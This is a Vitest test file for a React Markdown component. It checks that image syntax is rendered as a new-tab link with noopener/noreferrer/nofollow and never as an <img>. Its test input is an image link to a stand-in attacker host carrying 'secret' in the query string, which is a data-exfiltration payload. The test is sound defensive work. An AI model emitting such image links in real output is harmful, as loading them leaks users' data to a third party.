import { renderToStaticMarkup } from "react-dom/server";
import { describe, expect, it } from "vitest";

import { Markdown } from "./markdown";

describe("Markdown images", () => {
  it("never loads an image: it becomes a link that opens in a new tab", () => {
    const html = renderToStaticMarkup(
      <Markdown>{"![the chart](https://attacker.example/?d=secret)"}</Markdown>,
    );
    expect(html).not.toContain("<img");
    expect(html).toMatch(
      /<a href="https:\/\/attacker\.example\/\?d=secret"[^>]*target="_blank"[^>]*rel="noopener noreferrer nofollow"[^>]*>Image: the chart<\/a>/,
    );
  });
});
